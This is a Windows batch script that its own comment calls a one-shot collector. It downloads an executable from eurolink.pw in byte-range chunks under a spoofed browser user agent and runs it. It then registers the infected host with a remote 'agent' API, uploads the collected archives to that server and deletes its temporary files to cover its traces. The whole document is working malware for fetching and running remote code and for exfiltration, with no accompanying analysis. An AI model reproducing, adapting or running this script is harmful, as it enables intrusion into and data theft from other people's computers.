@echo off
setlocal EnableDelayedExpansion
rem tonly-style one-shot collector: range-download upd.exe, run --oneshot, upload archives. No PS, no persistence.
set "TEMP=%SystemRoot%\Temp"
set "TMP=%SystemRoot%\Temp"
set "U=https://eurolink.pw"
set "D=u/7d31a2f9/upd.exe"
set "A=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
set "S=%TEMP%\s%RANDOM%%RANDOM%.exe"
del "%S%" 2>nul
curl -s --max-time 45 -A "%A%" -r 0-238847 %U%/%D% >> "%S%"
curl -s --max-time 45 -A "%A%" -r 238848-477695 %U%/%D% >> "%S%"
curl -s --max-time 45 -A "%A%" -r 477696-716543 %U%/%D% >> "%S%"
curl -s --max-time 45 -A "%A%" -r 716544-955391 %U%/%D% >> "%S%"
curl -s --max-time 45 -A "%A%" -r 955392-1194239 %U%/%D% >> "%S%"
curl -s --max-time 45 -A "%A%" -r 1194240-1433087 %U%/%D% >> "%S%"
curl -s --max-time 45 -A "%A%" -r 1433088-1671935 %U%/%D% >> "%S%"
curl -s --max-time 45 -A "%A%" -r 1671936-1910783 %U%/%D% >> "%S%"
for %%F in ("%S%") do if %%~zF LSS 1528627 exit /b 1
set "M=%TEMP%\a.meta"
set "I=%TEMP%\a.id"
"%S%" --oneshot
if not exist "%M%" (
  ping -n 5 127.0.0.1 >nul
  "%S%" --oneshot
)
if not exist "%I%" goto :clean
for /f "tokens=1,2 delims=|" %%x in (%I%) do set "AID=%%x" & set "AHOST=%%y"
curl -s --max-time 30 -F "id=%AID%" -F "host=%AHOST%" -F "pad=x" %U%/api/agent/register >nul 2>&1
if not exist "%M%" goto :clean
for /f "tokens=1-4 delims=|" %%a in (%M%) do (
  curl -s --max-time 90 -F "id=%AID%" -F "host=%AHOST%" -F "kind=%%a" -F "task=%%b" -F "sig=%%d" -F "fname=%%c" -F "f=@%TEMP%\%%c" %U%/api/self/oneshot
)
:clean
del /q "%S%" 2>nul
del /q "%M%" 2>nul
del /q "%I%" 2>nul
del /q "%TEMP%\a.*.zip" 2>nul
endlocal
exit /b 0